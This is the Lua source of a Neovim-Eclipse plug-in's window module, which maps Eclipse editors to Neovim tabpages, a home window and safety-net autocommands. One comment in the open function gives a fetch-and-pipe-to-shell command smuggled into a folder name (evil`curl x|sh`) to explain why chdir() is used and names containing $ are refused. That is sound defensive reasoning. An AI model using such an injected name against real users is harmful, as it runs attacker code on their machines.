-- SPDX-FileCopyrightText: 2026 Jm6CnDDXBwFTakS
-- SPDX-License-Identifier: EPL-2.0

-- Installs the module `neovim4eclipse.windows`: a Neovim window per Eclipse editor, each alone in
-- its own tabpage (docs/design/WINDOWS.md; Java side `DocumentBuffers` and `EditorWindows`).
-- Argument: the home buffer's number. Returns the home window's id: the window the plug-in started
-- in, which shows a document when its editor has no window of its own, and is never closed by the
-- plug-in.
--
-- Why tabpages: one window per tab fills Neovim's screen, which is the attached editor's size
-- (VIEWPORT.md), so `H`, `L` and `Ctrl-D` match the editor, and window commands stay inside the
-- editor's tab. `'showtabline'` is set to 0, a setting the plug-in changes (docs/USER_GUIDE.md,
-- "Neovim settings the plug-in changes"): Neovim's default, 1, would show a tab line as soon as a
-- second editor has a window, and take a row from the editor.
--
-- The functions, each called by one of the short scripts in LuaScripts:
-- - `open(buf, folder)`: LuaScripts.OPEN_WINDOW.
-- - `show(win, buf)`: LuaScripts.SHOW_WINDOW.
-- - `travel(win, buf, line, col)`: LuaScripts.TRAVEL_WINDOW.
-- - `close(win, fallback)`: LuaScripts.CLOSE_WINDOW.
-- - `release(buf, fallback)`: LuaScripts.RELEASE_BUFFER.
-- - `home_buffer()`: LuaScripts.HOME_BUFFER; `close` and `release` use it too, for a fallback
--   buffer Neovim wiped.
-- - `is_side_window(win)`: whether a window is a floating or special one beside an editor's, where
--   `:q` is Neovim's (LuaScripts.WINDOW_COMMANDS).
--
-- Quietly means with `'eventignore'` set to `all`: what the plug-in does to a window that is not
-- the current one fires no autocommand, so Eclipse does not take it for something the user did.
-- Example: `nvim_win_set_buf` on a window of another tab enters it for a moment and fires
-- `BufEnter` (WINDOWS.md, E7), which Eclipse would follow as a jump.
--
-- The safety net: `WinClosed` sends `eclipse_window_closed(win)`, so that a window the user closed
-- in Neovim (`:tabclose`, a plug-in's `nvim_win_close`) is forgotten, and its editor gets a new one
-- at its next attach. The plug-in's own closes are quiet and do not send it. A home window closed
-- that way is opened again at once, in a tab of its own, before the command that closed it goes
-- on (M.home_closed): Neovim ends when its last window closes, and while the home window's tab is
-- there, a `:q` in the last editor closes only that editor's tab. Example: `:exe "1tabclose" | q`
-- closes the home window, then quits the editor; without the new home window, Neovim would end.
--
-- The second net, `WinNew`, closes a window Eclipse cannot show (a stray split, the quickfix
-- window) once the command that opened it is over; floats are left to `close_undrawn`
-- (LuaScripts.CLOSE_UNDRAWN_FLOAT). A changed buffer outlives that close, whatever its
-- `'bufhidden'`. Two kinds of window it hands to a page editor instead: a `:checkhealth` report's
-- and a help window (`:help`, `:helpgrep`). Their buffer stays, and `eclipse_view_page(kind, buf,
-- line)` asks Eclipse to show it in a page window of its own (`show_page`); the window it came in
-- closes, with no message (`docs/ARCHITECTURE.md`, decision 10). A window on a file (a picker's
-- split action) becomes an Eclipse split or editor tab on that file, at its cursor
-- (`take_file_window`).
--
-- The files, in the order they run, each a chunk of its own (Lua allows 200 locals in one, and
-- each file's helpers stay its own):
-- - init.lua (this one): the module's shared state, the editors' windows (`open`, `show`,
--   `travel`, `close`, `release`, the home window) and the helpers the others use.
-- - pages.lua: page windows (help, messages, `:checkhealth`).
-- - floats.lua: plug-ins' floating windows, and how Eclipse's routes leave them.
-- - start.lua: the floats a config opened while Neovim started.
-- - net.lua: the safety nets for windows opened some other way; it answers the home window.
--
-- How they share: this file puts what the files share, S (`neovim4eclipse.windows.shared`), in
-- `package.loaded`, and the module, M, on it (`S.module`); each other file starts by taking both
-- from there. The module itself is registered (`neovim4eclipse.windows` in `package.loaded`) by
-- the last file, net.lua, so that it is there only once every file has loaded: a file that fails
-- to load leaves no module half made for the other scripts to call. A value another file sets is
-- a field of S (`S.insert_float`); a table made once here is a local of each file that uses it
-- (`local own = S.own`, the same table); a helper another file calls is called as
-- `S.quietly(...)`. A rule worth keeping: a name with `S.` comes from another file. `M` is what
-- other modules and Eclipse's scripts call.
--
-- Sent as LuaScripts.WINDOWS (core/LuaModules runs each file as a chunk of its own).

local M = {}
-- What the module's files share (each is a chunk of its own, so a local of one is not
-- seen in another): the values that change as it runs, here, so that every file reads
-- and sets the same one; and the tables and helpers another file uses, set on S below
-- their definition (S.own = own). Example: M.home() opens the home window again when the
-- user closed it, and every later close (closable) compares with the new one.
local S = {
  -- The home buffer's number (the argument), made anew if Neovim wiped it (M.home_buffer).
  home_buf = tonumber((select(1, ...))),
  -- The home window: the one the plug-in started in (M.home opens it again if closed).
  home = vim.api.nvim_get_current_win(),
  -- The window the current insert began in when that is a plug-in's float or the command-line
  -- window (q:), whose keys are Neovim's, or nil for one begun in an editor's or a page's window
  -- (InsertEnter, floats.lua): leaving ends that insert (M.leave_float), not one begun elsewhere
  -- since.
  insert_float = nil,
  -- Whether the current insert began while the command-line window (q:) was open, in it or in a
  -- float over it (InsertEnter, floats.lua; begun again there after a Ctrl-O or an Esc too): such an
  -- insert ends wherever Neovim enters an editor's or a page's window with it (the guard of q:
  -- there). Kept as it begins, since q: may be gone by then.
  insert_over_cmdwin = false,
  -- Counts the inserts begun (InsertEnter, floats.lua), so that a stop asked for in this
  -- insert is told from one left over from an earlier insert (stop_insert_in_place).
  insert_seq = 0,
  -- The float that had the keyboard as Neovim's start ended, before any editor was
  -- shown (M.close_start_floats): the first editor takes it along (settle_start_float).
  pending_start_float = nil,
  -- How many windows Eclipse is opening right now (M.open): the net then waits (net.lua).
  opening = 0,
  -- Whether the net was to look at new windows meanwhile: it does once Eclipse's are open.
  net_waits = false,
  -- Whether Eclipse has shown an editor yet (M.show).
  editor_shown = false,
}
-- Registered first: the other files, each a chunk of its own, find what they share here
-- (core/LuaModules runs them in order, this one first), the module with it. The module
-- itself is registered by net.lua, the last.
S.module = M
package.loaded['neovim4eclipse.windows.shared'] = S

local group = vim.api.nvim_create_augroup('neovim4eclipse_windows', { clear = true })
S.group = group
--- What to call a floating window in a message: its buffer's filetype ("lazy",
--- "TelescopePrompt"), else "a plug-in".
local function float_name(win)
  local ok, ft = pcall(function() return vim.bo[vim.api.nvim_win_get_buf(win)].filetype end)
  return ok and ft ~= '' and ft or 'a plug-in'
end
S.float_name = float_name
-- The windows the plug-in opened and has not closed (the home window, the editors' and
-- the pages', these marked 'page'): any other plain window is a stray one (the WinNew
-- safety net, net.lua), and a floating or special one is a side window (M.is_side_window).
local own = { [S.home] = true }
S.own = own
-- Each page window's own buffer (M.open_page), which it keeps (M.restore_page).
local page_buf = {}
S.page_buf = page_buf
-- Each page window's kind: 'messages', 'help' or 'checkhealth' (M.open_page). It says
-- which buffers the window may change to: a help page follows Ctrl-] to another help
-- buffer (M.follow_page); every other change is put back.
local page_kind = {}
S.page_kind = page_kind
-- The windows the safety net has looked at, so that it knows a new one: only a new
-- window's :checkhealth report or help goes to a page editor (take_health_report,
-- take_help), never one the net saw before.
local seen = {}
S.seen = seen
for _, win in ipairs(vim.api.nvim_list_wins()) do
  seen[win] = true
end
-- The window each window was first entered from (WinEnter, by the WinNew net in net.lua);
-- one opened without entering it has none until it is entered. Kept per window, since
-- a check scheduled for an earlier window may be the one that finds a report.
local opened_from = {}
S.opened_from = opened_from
-- The editor's window the action behind each new window began in, through any window
-- the same action opened on the way. Example: fzf-lua's tab action on two files opens
-- the second tab page from the first, which is no editor's and is gone by the time the
-- net reaches the second, so it is worked out here, as each window opens.
local from_editor = {}
S.from_editor = from_editor
vim.o.showtabline = 0

--- Runs fn(...) without Neovim's file info message ('shortmess' F: putting a buffer in a
--- window gives one, as :b does, and two messages in a row would open Eclipse's output
--- popup; see SHOW_BUFFER), and returns its result. An error in fn is raised again once
--- 'shortmess' is back as it was.
local function without_file_info(fn, ...)
  local saved = vim.o.shortmess
  if not saved:find('F', 1, true) then
    vim.o.shortmess = saved .. 'F'
  end
  local ok, result = pcall(fn, ...)
  vim.o.shortmess = saved
  if not ok then
    error(result, 0)
  end
  return result
end

--- Runs fn(...) with every autocommand off ('eventignore' all) and without the file info
--- message, and returns its result.
local function quietly(fn, ...)
  local saved = vim.o.eventignore
  vim.o.eventignore = 'all'
  local ok, result = pcall(without_file_info, fn, ...)
  vim.o.eventignore = saved
  if not ok then
    error(result, 0)
  end
  return result
end
S.quietly = quietly

--- The home buffer's number: made anew, an unlisted scratch buffer as at start, if Neovim
--- wiped it (a plug-in's :bwipeout 2, its usual number, or one that wipes every buffer nvim_list_bufs() has),
--- and remembered, so that every later call and the home window agree on it. Eclipse
--- asks for it (HOME_BUFFER) when the home buffer it knows is gone.
function M.home_buffer()
  if not vim.api.nvim_buf_is_valid(S.home_buf) then
    S.home_buf = vim.api.nvim_create_buf(false, true)
  end
  return S.home_buf
end

--- Opens a new home window, quietly, in a tab of its own after the others, showing the home
--- buffer; the current window stays. No autocommand fires, so Eclipse sees no jump.
local function open_home()
  local buf = M.home_buffer()
  S.home = quietly(function()
    return vim.api.nvim_tabpage_get_win(vim.api.nvim_open_tabpage(buf, false, {}))
  end)
  own[S.home] = true
end

--- The home window, opened again if it was closed.
function M.home()
  if not vim.api.nvim_win_is_valid(S.home) then
    open_home()
  end
  return S.home
end

-- Whether M.home_closed opened a home window in this pass of the event loop (cleared by a
-- scheduled call): see below.
local reopened_this_pass = false

--- The home window is closing (net.lua's WinClosed, before Neovim frees it, so it is still valid
--- here and M.home would keep it): a new one opens at once, so that the rest of the command that
--- closed it (`:exe "1tabclose" | q`) finds a window to keep Neovim alive. Not while Neovim ends
--- (`v:exiting`; `:qa` and the last window's `:q` fire no WinClosed anyway, so they still end it).
--- At once only once in a pass of the event loop; a second close in the same pass (a script's
--- `:tabonly`, which closes every other tab, the new home's too, and would close each new one
--- again) leaves the reopen to M.home once the pass is over.
function M.home_closed()
  if vim.v.exiting ~= vim.NIL then
    return
  end
  if reopened_this_pass then
    vim.schedule(function()
      if vim.v.exiting == vim.NIL then
        M.home()
      end
    end)
    return
  end
  reopened_this_pass = true
  vim.schedule(function()
    reopened_this_pass = false
  end)
  -- Should Neovim refuse a new tab page here (a layout lock), M.home tries again after the pass.
  if not pcall(open_home) then
    vim.schedule(M.home)
  end
end

--- Shows buf in win without adding to win's jump history (:keepjumps). nvim_win_set_buf
--- and nvim_set_current_buf add a jump to the window they change, and the plug-in changes
--- windows behind the user's back: the window left behind by a travel got a jump each
--- time. With such stray jumps, Ctrl-O (and Ctrl-I) never ran out between two editors:
--- each found one more jump into the other file, and at the end of a window's history
--- Eclipse's Back (the fallback, SETUP) found the other editor again. Example: :e
--- other.txt, :e #, :e #, then Ctrl-O held down went back and forth for ever. The !
--- hides the buffer left even with changes, which live in Eclipse's document.
local function put_buf(win, buf)
  vim.api.nvim_win_call(win, function()
    vim.cmd('keepjumps buffer! ' .. buf)
  end)
end
S.put_buf = put_buf

--- Puts buf in win: as Neovim does it when win is current (BufEnter tells Eclipse), quietly if not.
local function set_buf(win, buf)
  if vim.api.nvim_win_get_buf(win) == buf then
    return
  end
  if win == vim.api.nvim_get_current_win() then
    without_file_info(put_buf, win, buf)
  else
    quietly(put_buf, win, buf)
  end
end

--- A window's folder, read by window and tabpage number: getcwd() inside nvim_win_call()
--- on a window of another tabpage answers with another window's folder (0.12.6).
local function folder_of(win)
  local at = vim.fn.win_id2tabwin(win)
  return vim.fn.getcwd(at[2], at[1])
end

--- Gives win a folder of its own (chdir(..., 'window'), never :lcd). Returns whether win
--- now works in folder, with a window-local folder. Silent, as chdir() is.
---
--- Why a folder with $ is refused: chdir() expands no backticks, wildcards or ~, so
--- nothing in a folder's name runs, but it does expand environment variables: a folder
--- named e$SHELL lands in e/bin/zsh (probed on 0.12.6), and DirChanged autocommands
--- would see that folder. With no $ in the name, chdir() lands in folder or, if it
--- fails, changes nothing; the check after it only says which. The cost: an editor on a
--- real folder with $ in its name keeps the folder it copied, as when chdir() fails.
---
--- Skipped only when win has a local folder that is folder already: a window with
--- none follows a later global :cd (example: Neovim's folder is the project's, the
--- window copies it without a local one, and a :cd /tmp in another editor moves it).
---
--- Paths are compared only by the one rule (PATHS, the first script the session
--- sends); without it nothing is changed and false is returned.
function M.set_folder(win, folder)
  local paths = package.loaded['neovim4eclipse.paths']
  if not paths or folder:find('$', 1, true) then
    return false
  end
  local at = vim.fn.win_id2tabwin(win)
  if vim.fn.haslocaldir(at[2], at[1]) == 1 and paths.same(folder_of(win), folder) then
    return true -- there already: no chdir(), so no DirChanged for nothing
  end
  vim.api.nvim_win_call(win, function()
    pcall(vim.fn.chdir, folder, 'window')
  end)
  return paths.same(folder_of(win), folder)
end

--- The window of an nvim_open_tabpage() that answered an error though the tab page is there, for
--- the buffer it was given: a plug-in's TabNew or BufWinEnter handler raised one, or Ctrl-C interrupted it. Vim's own
--- :tabedit goes on after such an error too. Read from Neovim's state, not from the error. tabs:
--- the tab pages there were before the call.
---
--- It is the first tab page made since (Neovim numbers them upward): made before any handler ran, so
--- one a handler opens comes after it. Which buffer it shows says nothing, since the handler may have
--- put another file there before it failed; M.show puts the editor's back. Were that window not taken,
--- the open would fail, the net would find a plug-in's window on the other file and have Eclipse go
--- there, and coming back would run the handler again, for ever.
local function opened_despite_error(tabs)
  local first = math.huge
  for _, tab in ipairs(vim.api.nvim_list_tabpages()) do
    if not vim.list_contains(tabs, tab) and not own[vim.api.nvim_tabpage_get_win(tab)] then
      first = math.min(first, tab)
    end
  end
  return first < math.huge and vim.api.nvim_tabpage_get_win(first) or nil
end

--- Shows a handler's error, as Neovim does for an autocommand's, without failing Eclipse's call.
local function show_handler_error(err)
  vim.api.nvim_echo({ { tostring(err), 'ErrorMsg' } }, true, {})
end

function M.open(buf, folder)
  if not vim.api.nvim_buf_is_valid(buf) then
    return -2 -- wiped in Neovim (:noautocmd bwipeout): Eclipse makes the buffer anew
  end
  -- Not entered: fires WinNew, TabNew, BufWinEnter and WinScrolled only (E7), so the
  -- user's BufWinEnter autocommands run, and Eclipse sees no switch. Without the file
  -- info putting the buffer in a window would give ('shortmess' F): Neovim shows it at
  -- its next redraw, for an editor the user opened in Eclipse.
  --
  -- S.opening tells the net (net.lua) to wait meanwhile: a plug-in's TabNew or WinNew handler
  -- that waits (vim.wait) lets scheduled work run, the net's look at new windows included,
  -- before this window is marked as Eclipse's. A count, not a flag: Eclipse can open the next
  -- editor's window while a handler still waits in this call.
  local tabs = vim.api.nvim_list_tabpages()
  S.opening = S.opening + 1
  local ok, tab = pcall(without_file_info, vim.api.nvim_open_tabpage, buf, false, {})
  S.opening = S.opening - 1
  local win
  if ok then
    win = vim.api.nvim_tabpage_get_win(tab)
  else
    win = opened_despite_error(tabs)
  end
  if win then
    own[win] = true
  end
  if S.net_waits and S.opening == 0 then
    S.net_waits = false
    vim.schedule(S.check_new_windows)
  end
  if not win then
    error(tab, 0) -- nothing opened, or another's window, which the net closes
  elseif not ok then
    show_handler_error(tab)
  end
  vim.api.nvim_win_call(win, function()
    -- A new window copies the jump history of the current one (E7): another editor's
    -- jumps. Ctrl-O in a fresh editor then has nowhere to go, as in a fresh Vim window.
    vim.cmd('clearjumps')
    -- The folder once, here, so a :lcd the user types stays with the editor. Without
    -- one, the window keeps the folder it copied from the current window (the editor
    -- attached before, as a Vim window inherits it). With 'autochdir', Neovim moves to
    -- the file's folder on entering the window anyway (checked on 0.12.6).
    -- A folder that does not exist (yet: a new file in a missing folder, written with
    -- :w ++p) is skipped, keeping the copied one. Silent: Neovim echoes the new folder,
    -- a message that would replace the one the user is reading (the write message of
    -- the :w that just opened another editor, say).
    -- chdir(), not :lcd: a command's argument goes through file-name expansion, where
    -- `...` runs a shell command, so a project folder named evil`curl x|sh` would run it
    -- the moment one of its files opened. chdir() runs nothing and says nothing, but it
    -- expands $VAR, so M.set_folder refuses a folder with $ in its name.
  end)
  if folder ~= nil and folder ~= '' and not vim.o.autochdir and vim.fn.isdirectory(folder) == 1 then
    M.set_folder(win, folder)
  end
  return win
end

--- Whether Neovim is in an insert, or in the one command of Ctrl-O inside one ('niI'), after
--- which the insert would go on.
local function in_insert()
  local mode = vim.api.nvim_get_mode().mode
  return mode:match('^[iR]') ~= nil or mode:match('^ni') ~= nil
end
S.in_insert = in_insert

--- Ends an insert that a plug-in carried out of its float, keeping the cursor of the window
--- Neovim is in now. For Eclipse's own routes the insert has ended already, in the float
--- (M.end_float_insert); this is what is left for a float that moved Neovim itself.
--- :stopinsert takes effect once the running call is over, in that window, and Esc moves the
--- cursor a column left there: it is put back as the insert ends, so the editor's caret
--- stays. Until then the cursor waits on the next character that is not white space, or
--- an empty line: an insert that has only auto-indented ('o' in the float, nothing typed)
--- ends by removing the white space at the cursor of the window Neovim is in, here the
--- document's. Example: 'o' in a float whose plug-in then enters the editor's window, the
--- document's cursor at the start of "    keep": the cursor waits on the k, and the line
--- keeps its indentation. A document of only white space, with no empty line, has no such
--- place: its line loses that white space (Eclipse's routes do not come here,
--- M.end_float_insert). After Ctrl-O no Esc comes and no indent is left, so there is nothing
--- to put back.
--- The insert ends in the window Neovim is in when the call is over, not in the one current
--- here: a caller that moves Neovim on after this calls it again from there (leave,
--- close_start_floats), so that that window's cursor waits too. Each window's cursor is put
--- back, current or not, while it still shows the buffer it was read in. Example:
--- close_start_floats leaves an undrawn start float for the window under it, then goes to
--- the attached editor's window in another tab page; without the second call the Insert
--- would end at the attached document's cursor, unguarded.
--- A window is guarded once per insert and buffer (guarded): asked again for the same one,
--- the cursor is already waiting, and reading it again would put the waiting place back
--- instead of the real one. Example: a hidden start float in the attached editor's tab page,
--- left for that editor's window (M.leave_float's stop), then close_start_floats' own check
--- there; the caret stays where it was.
local guarded = {} -- window -> { buf, insert_seq } while its cursor waits for the insert's end
local function stop_insert_in_place()
  if vim.api.nvim_get_mode().mode:match('^ni') then
    vim.cmd.stopinsert()
    return
  end
  local landed = vim.api.nvim_get_current_win()
  local shown = vim.api.nvim_win_get_buf(landed)
  local mark = guarded[landed]
  if not (mark and mark[1] == shown and mark[2] == S.insert_seq) then
    -- An entry from an earlier insert (its ModeChanged never came) is replaced, not trusted.
    local this = { shown, S.insert_seq }
    guarded[landed] = this
    local at = vim.api.nvim_win_get_cursor(landed)
    local safe = vim.fn.searchpos([[\S\|^$]], 'cnw')
    if safe[1] > 0 then
      pcall(vim.api.nvim_win_set_cursor, landed, { safe[1], safe[2] - 1 })
    end
    local function put_back()
      if guarded[landed] == this then
        guarded[landed] = nil
      end
      if vim.api.nvim_win_is_valid(landed) and vim.api.nvim_win_get_buf(landed) == shown then
        pcall(vim.api.nvim_win_set_cursor, landed, at)
      end
    end
    local ends = '[iR]*:*' -- the insert, or Replace, over
    vim.api.nvim_create_autocmd('ModeChanged', { once = true, pattern = ends, callback = put_back })
  end
  vim.cmd.stopinsert()
end
S.stop_insert_in_place = stop_insert_in_place

local prompt_start = vim.api.nvim_create_namespace('neovim4eclipse_prompt_start')
local prompt_entered = vim.api.nvim_create_augroup('neovim4eclipse_prompt_entered', { clear = true })

--- Runs leave(...), which takes Neovim out of the current window, so that an insert begun in the document goes on in it.
--- What it is for: a plug-in opens a float with the focus while the user types, and Eclipse goes back to the
--- document, where the insert goes on. But when Neovim leaves a buffer with 'buftype' "prompt" (`:help prompt-buffer`), it
--- ends the insert, whichever it is, and the letters typed next were commands: `CD` deleted a line's text. Neovim
--- has no switch for it, so the buffer is no prompt while it is left, but "nofile": as in a prompt, its text does not count
--- as unsaved, for Neovim (which would refuse to close the window) and for a plug-in that saves on BufLeave. Unless the
--- prompt's plug-in has set 'modified', which is how it keeps the text (`:help prompt-buffer`): then "acwrite", with
--- which Neovim refuses to unload the buffer and writes no file. (Known limit: prompt_getinput() has no answer for a
--- BufLeave handler meanwhile.) An insert begun in the float itself is to end (S.insert_float). Returns what leave returns; its error goes on.
---
--- The rest is what Neovim does besides. Making a buffer a prompt empties its 'comments' and moves the start of its input
--- (the mark `:`) to the last line: both are put back, the mark where an extmark has gone with its line, since a BufLeave
--- handler may add lines above it. And a prompt left in an insert is in one again when it is next
--- entered (`:help prompt-buffer`), so that a click on it is enough to answer: begun here at that BufEnter.
local function insert_goes_on(leave, ...)
  local buf = vim.api.nvim_get_current_buf()
  if S.insert_float ~= nil or vim.bo[buf].buftype ~= 'prompt' or not in_insert() then
    return leave(...)
  end
  local comments, start = vim.bo[buf].comments, vim.api.nvim_buf_get_mark(buf, ':')
  local _, line = pcall(vim.api.nvim_buf_set_extmark, buf, prompt_start, start[1] - 1, 0, {})
  quietly(function() -- no OptionSet
    local modified = vim.bo[buf].modified
    vim.bo[buf].buftype = modified and 'acwrite' or 'nofile'
    if modified then
      vim.bo[buf].modified = true -- again: an undo takes a change back, but not a prompt's mark
    end
  end)
  local ok, result = pcall(leave, ...)
  if vim.api.nvim_buf_is_loaded(buf) then -- a prompt's buffer may be unloaded or wiped with its window
    quietly(function()
      vim.bo[buf].buftype = 'prompt'
      vim.bo[buf].comments = comments
      local at = type(line) == 'number' and vim.api.nvim_buf_get_extmark_by_id(buf, prompt_start, line, {}) or {}
      if at[1] then
        pcall(vim.api.nvim_buf_set_mark, buf, ':', at[1] + 1, start[2], {}) -- refused past the last line
      end
      vim.api.nvim_buf_clear_namespace(buf, prompt_start, 0, -1)
    end)
    vim.api.nvim_clear_autocmds({ group = prompt_entered, buffer = buf })
    if vim.api.nvim_get_current_buf() ~= buf then
      vim.api.nvim_create_autocmd('BufEnter', { group = prompt_entered, buffer = buf, once = true, callback = function()
        -- Not if the plug-in has made it another buffer since, or one that takes no text (E21).
        if vim.api.nvim_get_mode().mode == 'n' and vim.bo[buf].buftype == 'prompt' and vim.bo[buf].modifiable then
          vim.cmd('startinsert!')
        end
      end })
    end
  end
  if not ok then
    error(result, 0)
  end
  return result
end
S.insert_goes_on = insert_goes_on

--- Whether M.show enters a window for win and buf: buf still there (a plug-in's :bwipeout
--- wipes it), and win the home window (-1) or a window still there.
local function shows(win, buf)
  return vim.api.nvim_buf_is_valid(buf) and (win < 0 or vim.api.nvim_win_is_valid(win))
end
S.shows = shows

--- keep_ex_mode: the editor shown draws Ex mode's window, so Ex mode stays open when its lines run in win.
function M.show(win, buf, keep_ex_mode)
  if not shows(win, buf) then
    -- -2: wiped in Neovim, Eclipse shows the home buffer; -1: closed in Neovim, Eclipse
    -- opens a new one
    return vim.api.nvim_buf_is_valid(buf) and -1 or -2
  end
  if win < 0 then
    win = M.home()
  end
  local current = vim.api.nvim_get_current_win()
  set_buf(win, buf)
  -- Not out of Ex mode (1q:) when its lines run in win and the editor draws its window: entering win would end it.
  -- Example: `b other.txt` typed there jumps in win; Eclipse brings other.txt's editor to the front and shows win, which
  -- shows the file already (ex_mode/init.lua, rule 5). Any other show of win (the same editor attached again) ends Ex
  -- mode, or the next line would be typed into the file.
  local ex = package.loaded['neovim4eclipse.ex_mode']
  if win ~= current and not (keep_ex_mode and ex and ex.runs_in and ex.runs_in(win)) then
    -- BufEnter, with the buffer Eclipse expects
    local ok, err = pcall(insert_goes_on, vim.api.nvim_set_current_win, win)
    if not ok and vim.api.nvim_get_current_win() ~= win then
      error(err, 0)
    elseif not ok then
      show_handler_error(err) -- a handler's (WinEnter, BufEnter), or Ctrl-C in one: win is entered
    end
  end
  S.editor_shown = true
  -- After entering win: a float moved while current would take Neovim back to its tab page.
  M.bring_start_floats(win, vim.v.vim_did_enter ~= 1 or S.pending_start_float ~= nil)
  S.settle_start_float(win)
  -- One check, where every show ends, from Neovim's state: in the editor's window, an insert
  -- begun in a float (any float, the one waiting or not, closed or left) ends here, or
  -- the keys meant for it would be typed into the document.
  if S.insert_float ~= nil and vim.api.nvim_get_current_win() == win and in_insert() then
    stop_insert_in_place()
  end
  return win
end

function M.travel(win, buf, line, col)
  quietly(function()
    put_buf(win, buf) -- no jump in the window left behind (see put_buf)
    local last = vim.api.nvim_buf_line_count(buf)
    pcall(vim.api.nvim_win_set_cursor, win, { math.max(1, math.min(line, last)), math.max(0, col) })
  end)
end

--- The buffer the home window shows instead of one being closed: fallback, which Eclipse
--- names (the attached buffer, or the home buffer), or the home buffer, made anew if need
--- be, when Neovim wiped fallback. The one rule for every close (M.close, M.release), so
--- that none puts a wiped buffer in a window. Example: a plug-in ran :bwipeout 2, the
--- home buffer Eclipse still names; closing the active editor shows a new home buffer
--- instead of failing with E86 (or leaving Neovim's own choice in the home window).
local function fallback_buf(fallback)
  return vim.api.nvim_buf_is_valid(fallback) and fallback or M.home_buffer()
end

--- Leaves win (quietly) for the home window showing fallback, if win is the current one.
--- An insert begun in a float that is still on, or that leaving a float has just ended
--- (leave_float_of: when Eclipse's first step failed), ends in the home window, where Neovim
--- is when the call is over: its cursor waits there (stop_insert_in_place), on the buffer
--- it shows by then. Example: 'o' in a picker's prompt, the first step lost, the editor
--- closed: the home buffer keeps its indentation.
local function leave(win, fallback)
  if win == vim.api.nvim_get_current_win() then
    local to = M.home()
    quietly(function()
      vim.api.nvim_set_current_win(to)
      put_buf(to, fallback_buf(fallback))
    end)
    if S.insert_float ~= nil and in_insert() then
      stop_insert_in_place()
    end
  end
end

--- Before a window on buf, not an editor's, closes with force or with its tab page: a changed buffer stays, hidden
--- (`:ls!` lists it). Without this its 'bufhidden' (wipe, delete, unload) would discard the changes with its last
--- window. Neovim's own answer decides, the one by which it refuses a close without force: 'modified' is always off in a
--- scratch buffer, and on in a prompt only if its plug-in set it, to keep the text (`:help prompt-buffer`). A document's
--- buffer stays as it is: its editor has its text.
function S.keep_changes(buf)
  if vim.bo[buf].modified and not M.is_document(buf) then
    vim.bo[buf].bufhidden = 'hide'
  end
end

--- Drops the note of a quit of win (host_commands.lua): the plug-in closes it itself, or Eclipse
--- does through it, which is no quit. Every close of a plain window in windows/ comes here first:
--- M.close, M.release and S.close_stray (net.lua).
local function forget_quit(win)
  local host = package.loaded['neovim4eclipse.host_commands'] -- sent after this script
  if host then
    return host.forget_quit(win)
  end
end

--- Closes a window the WinNew net does not leave open; whether it closed. A quit's note is kept
--- when it did not: the net may run inside a hook of that very quit (one that waits), which then
--- goes on and closes the window itself.
function S.close_stray(win)
  local noted = forget_quit(win)
  local closed = pcall(insert_goes_on, vim.api.nvim_win_close, win, true)
  if noted and vim.api.nvim_win_is_valid(win) then
    package.loaded['neovim4eclipse.host_commands'].keep_quit(win, noted)
  end
  return closed
end

--- Whether win is an editor's window that M.close and M.release close: still there, and
--- not the home window, which is never closed (it shows another buffer instead).
local function closable(win)
  return vim.api.nvim_win_is_valid(win) and win ~= S.home
end
S.closable = closable

--- Closes an editor's window quietly. It is forgotten here too: being quiet, the close
--- fires no WinClosed, which would.
local function close_quietly(win)
  quietly(vim.api.nvim_win_close, win, true)
  own[win] = nil
  page_buf[win] = nil
  page_kind[win] = nil
  seen[win] = nil -- no WinClosed while quiet
end

function M.close(win, fallback)
  forget_quit(win) -- also when it is gone already: its editor closes, so there is none to tell of
  if closable(win) then
    S.leave_float_of(win)
    leave(win, fallback)
    close_quietly(win)
  end
  return { M.home(), M.home_buffer() }
end

function M.release(buf, fallback)
  local closed = {}
  for _, win in ipairs(vim.fn.win_findbuf(buf)) do
    if win == S.home then
      set_buf(win, fallback_buf(fallback))
    elseif closable(win) then -- leaving a float may have closed one
      forget_quit(win)
      S.leave_float_of(win)
      leave(win, fallback)
      close_quietly(win)
      closed[#closed + 1] = win
    end
  end
  return { closed, M.home_buffer() }
end

--- Whether win (0: the current one) is a window Neovim opened beside an editor's for a
--- moment, which :q, :close and Ctrl-W c close in Neovim, not the editor: a floating
--- window the user entered (hover documentation, a plug-in's picker) or one of Neovim's
--- special windows the safety net (net.lua) leaves open (the command-line window).
--- Example: a second K into a hover float, then :q closes the float.
function M.is_side_window(win)
  win = win == 0 and vim.api.nvim_get_current_win() or win
  return not own[win] and vim.fn.win_gettype(win) ~= ''
end

--- Why :tabonly! does not run (WINDOW_COMMANDS refuses it): it would discard the changes of
--- every other editor tab at once, where Vim's keeps their buffers hidden.
M.TABS = "with ! it would discard every other editor tab's changes; :tabonly asks about them"
--- Whether win shows one of ui2's own buffers (its command line, messages, pager or
--- prompt; LuaScripts.UI2): Neovim's own windows, which the safety net leaves alone.
local function shows_ui2_buffer(win)
  local ui2 = package.loaded['vim._core.ui2']
  if not ui2 or not vim.api.nvim_win_is_valid(win) then
    return false
  end
  local buf = vim.api.nvim_win_get_buf(win)
  for _, own in pairs(ui2.bufs) do
    if own == buf then
      return true
    end
  end
  return false
end
S.shows_ui2_buffer = shows_ui2_buffer
-- 'mouse', told to Eclipse, which checks it before it sends a click on a grid (a floating
-- window, q:, a page; util/MouseOption). Eclipse cannot ask at the click: Neovim holds an
-- option read while it waits for a key (after f or r). Nor can Neovim drop the click as
-- it reads it: vim.on_key runs after mappings, and dropping the first key of a mapping's
-- right-hand side would run the rest as commands on the user's text. Told at each change
-- (OptionSet), and looked at again at each mode change and buffer enter and at every
-- SafeState, as Neovim is about to wait for a key: OptionSet does not fire for a
-- :noautocmd set, nor for one made inside another autocommand that is not ++nested (a
-- plug-in's config run on lazy.nvim's VeryLazy, a User event), and SafeState comes before
-- the next key all the same, except where SafeState does not (an operator pending,
-- completion, Terminal mode: setup.lua's mode report). "h" means every mode in a help
-- buffer, so there it is told with an "a". Example: "nvi"; "ha" in :help with "h".
local told_mouse
local function tell_mouse()
  local value = vim.o.mouse
  if value:find('h', 1, true) and vim.bo.buftype == 'help' then
    value = value .. 'a'
  end
  if value ~= told_mouse then
    told_mouse = value
    vim.rpcnotify(vim.g.neovim4eclipse_channel or 0, 'eclipse_mouse_option', value)
  end
end
vim.api.nvim_create_autocmd({ 'ModeChanged', 'BufEnter', 'BufWinEnter', 'UIEnter', 'SafeState' },
  { group = group, callback = tell_mouse })
vim.api.nvim_create_autocmd('OptionSet',
  { group = group, pattern = { 'mouse', 'buftype' }, callback = tell_mouse })
tell_mouse()
